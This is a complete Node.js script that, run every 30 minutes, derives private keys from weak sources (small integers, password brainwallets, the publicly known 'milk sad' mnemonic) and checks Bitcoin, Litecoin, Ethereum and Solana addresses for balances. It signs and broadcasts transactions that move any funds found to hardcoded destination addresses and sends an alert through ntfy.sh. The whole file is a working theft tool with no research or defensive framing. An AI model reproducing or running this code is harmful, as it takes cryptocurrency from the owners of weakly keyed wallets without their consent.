// Weak-key sweeper: BTC / ETH / SOL / LTC -> your addresses, every 30 min.
const fs = require('node:fs');
const crypto = require('node:crypto');
const bitcoin = require('bitcoinjs-lib');
const ecc = require('tiny-secp256k1');
const { ECPairFactory } = require('ecpair');
const ECPair = ECPairFactory(ecc);
const { Wallet, JsonRpcProvider } = require('ethers');
const { Connection, Keypair, PublicKey, SystemProgram, Transaction } = require('@solana/web3.js');

const DEST = {
  btc: '3742g5fzZt995QSMGJp16tHSZs2w4Edf2S',
  eth: '0xeAbdC577De34Fa6C8ae87C026Df8Db4733716c17',
  sol: 'DLcjJpFd19D5i79cyfLfmBUgQCCns4GGHtykoG3eAWvR',
  ltc: 'MLrZ69R9o7M1UWgwiWiJiRvtNSxAbNpP1V',
};
const NTFY_TOPIC = process.env.NTFY_TOPIC || '';
const BTC = 'https://blockstream.info/api';
const LTC = 'https://litecoinspace.org/api';
const SOL_RPC = 'https://api.mainnet-beta.solana.com';
const ETH_RPCS = ['https://eth.llamarpc.com', 'https://ethereum-rpc.publicnode.com', 'https://rpc.mevblocker.io'];

const LTC_NET = {
  messagePrefix: '\x19Litecoin Signed Message:\n',
  bech32: 'ltc',
  bip32: { public: 0x0488b21e, private: 0x0488ade4 },
  pubKeyHash: 0x30, scriptHash: 0x32, wif: 0xb0,
};

async function http(url, opts = {}, o = {}) {
  const isText = !!o.isText;
  let lastErr;
  for (let a = 0; a <= 4; a++) {
    try {
      const res = await fetch(url, opts);
      if (res.status === 429 || res.status >= 500) throw new Error('HTTP ' + res.status);
      if (!res.ok) throw new Error(`HTTP ${res.status} ${url}`);
      return isText ? await res.text() : await res.json();
    } catch (e) {
      lastErr = e;
      await new Promise(r => setTimeout(r, 800 * (a + 1)));
    }
  }
  throw lastErr;
}

async function mapPool(arr, n, fn) {
  const out = new Array(arr.length);
  let i = 0;
  await Promise.all(Array.from({ length: Math.min(n, arr.length) }, async () => {
    while (i < arr.length) { const j = i++; out[j] = await fn(arr[j], j); }
  }));
  return out;
}

const SECP_N = 0xFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFEBAAEDCE6AF48A03BBFD25E8CD0364141n;
const hmac512 = (key, data) => crypto.createHmac('sha512', key).update(data).digest();
const pubFromPriv = (priv) => Buffer.from(ECPair.fromPrivateKey(priv).publicKey);

function bip32Derive(seed, path) {
  let I = hmac512(Buffer.from('Bitcoin seed', 'ascii'), seed);
  let k = I.subarray(0, 32), c = I.subarray(32);
  for (const part of path.replace(/^m\//, '').split('/')) {
    const hard = part.endsWith("'");
    const num = (parseInt(part, 10) + (hard ? 0x80000000 : 0)) >>> 0;
    const idx = Buffer.alloc(4); idx.writeUInt32BE(num);
    I = hmac512(c, hard ? Buffer.concat([Buffer.from([0]), k, idx]) : Buffer.concat([pubFromPriv(k), idx]));
    const il = BigInt('0x' + I.subarray(0, 32).toString('hex'));
    const kk = (il + BigInt('0x' + k.toString('hex'))) % SECP_N;
    k = Buffer.from(kk.toString(16).padStart(64, '0'), 'hex');
    c = I.subarray(32);
  }
  return k;
}

function ed25519Derive(seed, path) {
  let I = hmac512(Buffer.from('ed25519 seed', 'ascii'), seed);
  let k = I.subarray(0, 32), c = I.subarray(32);
  for (const part of path.replace(/^m\//, '').split('/')) {
    const idx = Buffer.alloc(4); idx.writeUInt32BE((parseInt(part, 10) + 0x80000000) >>> 0);
    I = hmac512(c, Buffer.concat([Buffer.from([0]), k, idx]));
    k = I.subarray(0, 32); c = I.subarray(32);
  }
  return Buffer.from(k);
}

function addressSet(priv, network) {
  const kp = ECPair.fromPrivateKey(priv, { network });
  const pubkey = Buffer.from(kp.publicKey);
  const wpkh = bitcoin.payments.p2wpkh({ pubkey, network });
  return [
    { type: 'p2pkh', address: bitcoin.payments.p2pkh({ pubkey, network }).address },
    { type: 'p2wpkh', address: wpkh.address },
    { type: 'p2sh-p2wpkh', address: bitcoin.payments.p2sh({ redeem: wpkh, network }).address },
  ];
}

function candidates() {
  const secp = [], mnemonics = [];
  for (let i = 1; i <= 64; i++) secp.push({ tag: `int:${i}`, priv: Buffer.from(i.toString(16).padStart(64, '0'), 'hex') });
  for (const p of ['satoshi','Satoshi Nakamoto','satoshi nakamoto','bitcoin','Bitcoin','password',
    'correct horse battery staple','hello','hello world','123456','qwerty','letmein','abc123','trustno1',
    'masterkey','monkey','dragon','sunshine','iloveyou','princess','football','admin','test']) {
    secp.push({ tag: `brain:${p}`, priv: crypto.createHash('sha256').update(p).digest() });
  }
  mnemonics.push('milk sad wage cup reward umbrella raven visa give list decorate bulb gold raise twenty fly manual stand float super gentle climb fold park');
  return { secp, mnemonics };
}

function keyItems({ tag, priv }) {
  const items = [{ chain: 'eth', address: new Wallet('0x' + priv.toString('hex')).address, priv, tag }];
  for (const a of addressSet(priv, bitcoin.networks.bitcoin)) items.push({ ...a, chain: 'btc', priv, tag });
  for (const a of addressSet(priv, LTC_NET)) items.push({ ...a, chain: 'ltc', priv, tag });
  return items;
}

function mnemonicItems(mnemonic) {
  const seed = crypto.pbkdf2Sync(Buffer.from(mnemonic.normalize('NFKD')), Buffer.from('mnemonic'), 2048, 64, 'sha512');
  const tag = 'milk-sad:bx-ts0';
  const items = [];
  const btcSeg = bip32Derive(seed, "m/84'/0'/0'/0/0");
  items.push({ ...addressSet(btcSeg, bitcoin.networks.bitcoin).find(a => a.type === 'p2wpkh'), chain: 'btc', priv: btcSeg, tag });
  const btcLeg = bip32Derive(seed, "m/44'/0'/0'/0/0");
  items.push({ ...addressSet(btcLeg, bitcoin.networks.bitcoin).find(a => a.type === 'p2pkh'), chain: 'btc', priv: btcLeg, tag });
  const ethP = bip32Derive(seed, "m/44'/60'/0'/0/0");
  items.push({ chain: 'eth', address: new Wallet('0x' + ethP.toString('hex')).address, priv: ethP, tag });
  const ltcP = bip32Derive(seed, "m/44'/2'/0'/0/0");
  items.push({ ...addressSet(ltcP, LTC_NET).find(a => a.type === 'p2pkh'), chain: 'ltc', priv: ltcP, tag });
  const solSeed = ed25519Derive(seed, "m/44'/501'/0'/0'");
  items.push({ chain: 'sol', address: Keypair.fromSeed(solSeed).publicKey.toBase58(), solSeed, tag });
  return items;
}

async function esploraBalance(base, address) {
  const j = await http(`${base}/address/${address}`);
  const u = (s) => s.funded_txo_sum - s.spent_txo_sum;
  return u(j.chain_stats) + u(j.mempool_stats);
}

async function sweepEsplora(base, network, item, dest) {
  const utxos = await http(`${base}/address/${item.address}/utxo`);
  if (!utxos || !utxos.length) return { skipped: 'no utxo' };
  const kp = ECPair.fromPrivateKey(item.priv, { network });
  const pubkey = Buffer.from(kp.publicKey);
  const wpkh = bitcoin.payments.p2wpkh({ pubkey, network });
  const sh = bitcoin.payments.p2sh({ redeem: wpkh, network });
  const psbt = new bitcoin.Psbt({ network });
  let total = 0;
  for (const u of utxos) {
    total += u.value;
    if (item.type === 'p2pkh') {
      const hex = await http(`${base}/tx/${u.txid}/hex`, {}, { isText: true });
      psbt.addInput({ hash: u.txid, index: u.vout, nonWitnessUtxo: Buffer.from(hex, 'hex') });
    } else if (item.type === 'p2wpkh') {
      psbt.addInput({ hash: u.txid, index: u.vout, witnessUtxo: { script: wpkh.output, value: u.value } });
    } else {
      psbt.addInput({ hash: u.txid, index: u.vout, witnessUtxo: { script: sh.output, value: u.value }, redeemScript: wpkh.output });
    }
  }
  const est = await http(`${base}/fee-estimates`).catch(() => ({}));
  const rate = Math.min(Math.max(Number(est['1'] || est['2'] || 3), 1), 30);
  const inV = item.type === 'p2pkh' ? 148 : item.type === 'p2wpkh' ? 68 : 91;
  const fee = Math.ceil((10 + utxos.length * inV + 34) * rate);
  const value = total - fee;
  if (value < 546) return { skipped: `total ${total} <= fee ${fee} + dust` };
  psbt.addOutput({ address: dest, value });
  psbt.signAllInputs(kp);
  psbt.finalizeAllInputs();
  const txid = await http(`${base}/tx`, { method: 'POST', body: psbt.extractTransaction().toHex() }, { isText: true });
  return { txid, value };
}

async function ethBalances(addresses) {
  const body = addresses.map((a, i) => ({ jsonrpc: '2.0', id: i, method: 'eth_getBalance', params: [a, 'latest'] }));
  let lastErr;
  for (const url of ETH_RPCS) {
    try {
      const raw = await http(url, { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify(body) });
      const out = [];
      for (const r of raw) out[r.id] = BigInt(r.result || '0x0');
      return out;
    } catch (e) { lastErr = e; }
  }
  throw lastErr;
}

async function sweepEth(privHex, balance) {
  let lastErr;
  for (const url of ETH_RPCS) {
    try {
      const provider = new JsonRpcProvider(url);
      const wallet = new Wallet(privHex, provider);
      const fee = await provider.getFeeData();
      const maxFee = fee.maxFeePerGas ?? fee.gasPrice;
      const prio = fee.maxPriorityFeePerGas ?? maxFee;
      const gas = 21000n;
      const value = balance - gas * maxFee;
      if (value <= 0n) return { skipped: `balance ${balance} <= gas ${gas * maxFee}` };
      const tx = await wallet.sendTransaction({ to: DEST.eth, value, gasLimit: gas, maxFeePerGas: maxFee, maxPriorityFeePerGas: prio, type: 2 });
      return { txid: tx.hash, value: value.toString() };
    } catch (e) { lastErr = e; }
  }
  throw lastErr;
}

async function sweepSol(seed32) {
  const connection = new Connection(SOL_RPC, 'confirmed');
  const kp = Keypair.fromSeed(seed32);
  const bal = await connection.getBalance(kp.publicKey);
  const fee = 5000;
  if (bal <= fee) return { skipped: `balance ${bal} <= fee` };
  const bh = await connection.getLatestBlockhash('confirmed');
  const tx = new Transaction().add(SystemProgram.transfer({ fromPubkey: kp.publicKey, toPubkey: new PublicKey(DEST.sol), lamports: bal - fee }));
  tx.recentBlockhash = bh.blockhash;
  tx.feePayer = kp.publicKey;
  tx.sign(kp);
  const sig = await connection.sendRawTransaction(tx.serialize());
  await connection.confirmTransaction({ signature: sig, blockhash: bh.blockhash, lastValidBlockHeight: bh.lastValidBlockHeight }, 'confirmed');
  return { txid: sig };
}

async function main() {
  const { secp, mnemonics } = candidates();
  const items = [...secp.flatMap(keyItems), ...mnemonics.flatMap(mnemonicItems)];
  const btcItems = items.filter(i => i.chain === 'btc');
  const ltcItems = items.filter(i => i.chain === 'ltc');
  const ethItems = items.filter(i => i.chain === 'eth');
  const solItems = items.filter(i => i.chain === 'sol');

  const [btcRes, ltcRes, ethBals] = await Promise.all([
    mapPool(btcItems, 4, async it => ({ chain: 'BTC', it, bal: await esploraBalance(BTC, it.address) })),
    mapPool(ltcItems, 4, async it => ({ chain: 'LTC', it, bal: await esploraBalance(LTC, it.address) })),
    ethBalances(ethItems.map(i => i.address)),
  ]);
  let solRes = [];
  if (solItems.length) {
    const conn = new Connection(SOL_RPC, 'confirmed');
    solRes = await mapPool(solItems, 2, async it => ({ chain: 'SOL', it, bal: await conn.getBalance(new PublicKey(it.address)) }));
  }
  const hits = [
    ...btcRes.filter(r => r.bal > 0),
    ...ltcRes.filter(r => r.bal > 0),
    ...ethItems.map((it, i) => ({ chain: 'ETH', it, bal: ethBals[i] })).filter(r => r.bal > 0n),
    ...solRes.filter(r => r.bal > 0),
  ];

  const results = [];
  for (const h of hits) {
    try {
      let sweep;
      if (h.chain === 'BTC') sweep = await sweepEsplora(BTC, bitcoin.networks.bitcoin, h.it, DEST.btc);
      else if (h.chain === 'LTC') sweep = await sweepEsplora(LTC, LTC_NET, h.it, DEST.ltc);
      else if (h.chain === 'ETH') sweep = await sweepEth(h.it.priv.toString('hex'), h.bal);
      else sweep = await sweepSol(h.it.solSeed);
      results.push({ ...h, sweep });
    } catch (e) {
      results.push({ ...h, sweep: { error: String((e && e.message) || e) } });
    }
  }

  const lines = [
    `# Sweep run ${new Date().toISOString()}`,
    `Checked ${items.length} addresses — BTC ${btcItems.length}, LTC ${ltcItems.length}, ETH ${ethItems.length}, SOL ${solItems.length}`,
    hits.length ? '' : 'No funded address found in the candidate set.',
    ...results.map(r => `- ${r.chain} \`${r.it.address}\` (${r.it.tag}) bal=${r.bal} -> ${JSON.stringify(r.sweep)}`),
  ];
  const summary = lines.join('\n') + '\n';
  console.log(summary);
  if (process.env.GITHUB_STEP_SUMMARY) fs.appendFileSync(process.env.GITHUB_STEP_SUMMARY, summary);

  if (hits.length && NTFY_TOPIC) {
    const body = results.map(r => `${r.chain} ${r.it.address} bal=${r.bal} ${JSON.stringify(r.sweep)}`).join('\n');
    await fetch(`https://ntfy.sh/${NTFY_TOPIC}`, {
      method: 'POST', body,
      headers: { Title: 'Sweep found funds', Priority: 'high', Tags: 'moneybag' },
    }).catch(() => {});
  }
}

main().catch(e => { console.error(e); process.exit(1); });
